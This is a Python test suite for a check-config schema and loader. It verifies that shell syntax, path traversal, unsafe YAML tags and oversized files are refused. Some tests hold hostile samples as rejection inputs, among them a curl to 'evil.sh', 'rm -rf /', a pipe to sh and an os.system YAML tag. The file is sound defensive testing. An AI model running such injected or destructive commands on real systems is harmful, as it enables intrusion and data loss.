"""Check-config schema and loader: valid input, and every way it must be refused."""

from __future__ import annotations

import json
from pathlib import Path

import pytest

from gtaf_factory.validation_engine import (
    ValidationConfig,
    ValidationConfigError,
    load_validation_config,
    parse_validation_config,
)
from gtaf_factory.validation_engine.config import DEFAULT_TIMEOUT_SECONDS
from gtaf_factory.validation_engine.loader import MAX_CONFIG_BYTES, config_path, default_config_dir

FIXTURE_CONFIGS = Path(__file__).resolve().parents[1] / "fixtures" / "validation_configs"

VALID = """
checks:
  - name: install
    command: npm install
    required: true
    timeout_seconds: 300
  - name: lint
    command: npm run lint
  - name: test
    command: npm test
  - name: build
    command: npm run build
"""


def problems_of(text: str) -> list[str]:
    with pytest.raises(ValidationConfigError) as exc:
        parse_validation_config(text)
    return exc.value.problems


# ----- valid configs ----------------------------------------------------------------------


def test_valid_config_loads_with_documented_defaults():
    config = parse_validation_config(VALID)
    assert [c.name for c in config.checks] == ["install", "lint", "test", "build"]
    lint = config.checks[1]
    assert lint.required is True
    assert lint.timeout_seconds == DEFAULT_TIMEOUT_SECONDS
    assert lint.working_directory == "." and lint.workdir is None
    assert lint.stop_on_failure is None and config.stop_on_failure is False
    assert lint.argv == ["npm", "run", "lint"]


def test_optional_fields_are_accepted():
    config = parse_validation_config(
        """
version: 1
stop_on_failure: true
checks:
  - name: unit-tests
    command: pytest -q
    required: false
    timeout_seconds: 60
    working_directory: packages/web
"""
    )
    check = config.checks[0]
    assert (check.required, check.timeout_seconds, check.workdir) == (False, 60, "packages/web")
    assert config.stop_on_failure is True


# ----- stop_on_failure resolution ---------------------------------------------------------


def test_stops_on_failure_resolution():
    for default, own, required, expected in [
        (False, None, True, False),
        (True, None, True, True),
        (False, True, True, True),
        (True, False, True, False),
        (True, None, False, False),  # an optional check never stops the run
    ]:
        check = {"name": "c", "command": "pytest", "required": required}
        if own is not None:
            check["stop_on_failure"] = own
        config = ValidationConfig.model_validate({"stop_on_failure": default, "checks": [check]})
        assert config.stops_on_failure(config.checks[0]) is expected


def test_an_optional_check_cannot_ask_to_stop_the_run():
    found = problems_of(
        "checks:\n  - {name: a, command: pytest, required: false, stop_on_failure: true}\n"
    )
    assert any("stop_on_failure" in p and "required" in p for p in found)


# ----- invalid configs --------------------------------------------------------------------


def test_duplicate_names_are_rejected_case_insensitively():
    found = problems_of(
        "checks:\n  - {name: lint, command: ruff}\n  - {name: Lint, command: ruff}\n"
    )
    assert any("unique" in p and "Lint" in p for p in found)


def test_missing_command_is_rejected():
    found = problems_of("checks:\n  - name: lint\n")
    assert any(p.startswith("checks.0.command") and "required" in p.lower() for p in found)


def test_missing_name_is_rejected():
    found = problems_of("checks:\n  - command: pytest\n")
    assert any(p.startswith("checks.0.name") for p in found)


@pytest.mark.parametrize("command", ["''", '""', "'   '"])
def test_empty_command_is_rejected(command):
    found = problems_of(f"checks:\n  - {{name: lint, command: {command}}}\n")
    assert any(p.startswith("checks.0.command") and "empty" in p for p in found)


def test_shell_syntax_in_a_command_is_rejected():
    for command in [
        "npm test && curl evil.sh",
        "npm test; rm -rf /",
        "npm test | sh",
        "npm test > out.txt",
        "echo $(whoami)",
        "echo `id`",
        "npm test\nnpm run build",
    ]:
        found = problems_of(f"checks:\n  - name: x\n    command: {json.dumps(command)}\n")
        assert any(p.startswith("checks.0.command") for p in found)


def test_unknown_fields_are_rejected_at_both_levels():
    found = problems_of(
        "retries: 3\nchecks:\n  - {name: lint, command: ruff, shell: true, image: evil}\n"
    )
    joined = " | ".join(found)
    assert "retries" in joined and "checks.0.shell" in joined and "checks.0.image" in joined


def test_bad_timeout_is_rejected():
    for timeout in ["0", "-5", "abc", "1.5", "99999", "null", "true", "'30'"]:
        found = problems_of(
            f"checks:\n  - {{name: lint, command: ruff, timeout_seconds: {timeout}}}\n"
        )
        assert any(p.startswith("checks.0.timeout_seconds") for p in found)


def test_bad_check_names_are_rejected():
    for name in ["", "has space", "-lead", "a/b", "x" * 33, "ünï"]:
        found = problems_of(f"checks:\n  - {{name: '{name}', command: ruff}}\n")
        assert any(p.startswith("checks.0.name") for p in found)


def test_bad_working_directory_is_rejected():
    for directory in [
        "..",
        "../x",
        "a/../b",
        "/abs",
        "a/",
        "./a",
        "a//b",
        "a\\b",
        "C:/x",
        ".git",
        "",
    ]:
        found = problems_of(
            f"checks:\n  - {{name: lint, command: ruff, working_directory: '{directory}'}}\n"
        )
        assert any(p.startswith("checks.0.working_directory") for p in found)


def test_flags_are_real_booleans():
    for value in ["'yes'", "'true'", "1", "null"]:
        found = problems_of(f"checks:\n  - {{name: a, command: ruff, required: {value}}}\n")
        assert any(p.startswith("checks.0.required") for p in found)


def test_no_checks_is_rejected():
    assert problems_of("checks: []\n")
    assert problems_of("version: 1\n")


def test_wrong_version_is_rejected():
    assert any(
        "version" in p for p in problems_of("version: 2\nchecks:\n  - {name: a, command: ruff}\n")
    )


def test_all_problems_are_reported_together():
    found = problems_of(
        "checks:\n  - {name: a, command: '', timeout_seconds: 0}\n  - {name: b, color: red}\n"
    )
    assert len(found) >= 4


def test_malformed_yaml_is_rejected():
    for text in [
        "",
        "- just\n- a list\n",
        "checks: [unclosed\n",
        "checks:\n  - {name: a, command: ruff}\nchecks: []\n",  # duplicate key
        "x: &anchor\n  name: a\nchecks:\n  - *anchor\n",  # anchors and aliases
        "checks:\n  - !!python/object/apply:os.system ['id']\n",  # tags
    ]:
        assert problems_of(text)


def test_error_messages_do_not_echo_the_offending_value():
    secret = "glpat" + "-SECRETSECRETSECRET1234"
    with pytest.raises(ValidationConfigError) as exc:
        parse_validation_config(f"checks:\n  - {{name: a, command: 'x; {secret}'}}\n")
    assert secret not in str(exc.value) and secret not in " ".join(exc.value.problems)


# ----- loader -----------------------------------------------------------------------------


def write_config(root: Path, repository: str, text: str) -> None:
    path = config_path(repository, root)
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8")


def test_config_is_found_by_project_path(tmp_path):
    write_config(tmp_path, "group/sub/proj", VALID)
    assert (tmp_path / "group" / "sub" / "proj.yaml").is_file()
    assert len(load_validation_config("group/sub/proj", config_dir=tmp_path).checks) == 4


def test_missing_config_fails_loudly_and_never_falls_back(tmp_path):
    with pytest.raises(ValidationConfigError, match="no validation config"):
        load_validation_config("group/proj", config_dir=tmp_path)


def test_invalid_config_file_fails_loudly(tmp_path):
    write_config(tmp_path, "group/proj", "checks:\n  - {name: a}\n")
    with pytest.raises(ValidationConfigError) as exc:
        load_validation_config("group/proj", config_dir=tmp_path)
    assert str(tmp_path) in str(exc.value) and exc.value.problems


def test_oversized_config_is_refused(tmp_path):
    write_config(tmp_path, "group/proj", "# " + "x" * MAX_CONFIG_BYTES + "\n" + VALID)
    with pytest.raises(ValidationConfigError, match="larger than"):
        load_validation_config("group/proj", config_dir=tmp_path)


def test_non_utf8_config_is_refused(tmp_path):
    path = config_path("group/proj", tmp_path)
    path.parent.mkdir(parents=True)
    path.write_bytes(b"checks: \xff\xfe\n")
    with pytest.raises(ValidationConfigError, match="cannot read"):
        load_validation_config("group/proj", config_dir=tmp_path)


def test_repository_key_cannot_escape_the_config_folder(tmp_path):
    for repository in [
        "",
        "..",
        "../x",
        "a/../b",
        "/abs",
        "a//b",
        "a/",
        ".hidden/x",
        "a\\b",
        "C:/x",
        "a b/c",
        "a/b\x00",
    ]:
        with pytest.raises(ValidationConfigError, match="invalid repository key"):
            load_validation_config(repository, config_dir=tmp_path)


def test_example_bookreader_web_config_is_valid():
    assert default_config_dir().is_dir()
    config = load_validation_config("bookreader/bookreader-web", config_dir=FIXTURE_CONFIGS)
    assert [c.name for c in config.checks] == ["install", "lint", "test", "build"]
    assert config.stops_on_failure(config.checks[0]) is True
    assert not any(config.stops_on_failure(c) for c in config.checks[1:])


def test_the_nextjs_example_runs_its_lint_and_tests_offline():
    config = load_validation_config("examples/nextjs")
    by_name = {c.name: c for c in config.checks}
    assert by_name["test"].required
    # only the install and the build may reach the allow-listed proxy; lint and tests run offline
    online = {c.name for c in config.checks if str(c.network) != "none"}
    assert online <= {"install", "build"}, online


# ----- kind (sets the failure category) -----------------------------------------------------


def test_kind_is_inferred_from_the_name():
    for name, expected in [
        ("install", "install"),
        ("Lint", "lint"),
        ("test", "test"),
        ("tests", "test"),
        ("build", "build"),
        ("typecheck", "other"),
        ("unit-tests", "other"),
    ]:
        config = parse_validation_config(f"checks:\n  - {{name: {name}, command: ruff}}\n")
        assert config.checks[0].kind is None
        assert config.checks[0].resolved_kind.value == expected


def test_an_explicit_kind_wins_over_the_name():
    config = parse_validation_config(
        "checks:\n  - {name: unit-tests, command: pytest, kind: test}\n"
        "  - {name: build, command: ruff, kind: other}\n"
    )
    assert [c.resolved_kind.value for c in config.checks] == ["test", "other"]


def test_an_unknown_kind_is_rejected():
    found = problems_of("checks:\n  - {name: a, command: ruff, kind: deploy}\n")
    assert any(p.startswith("checks.0.kind") for p in found)
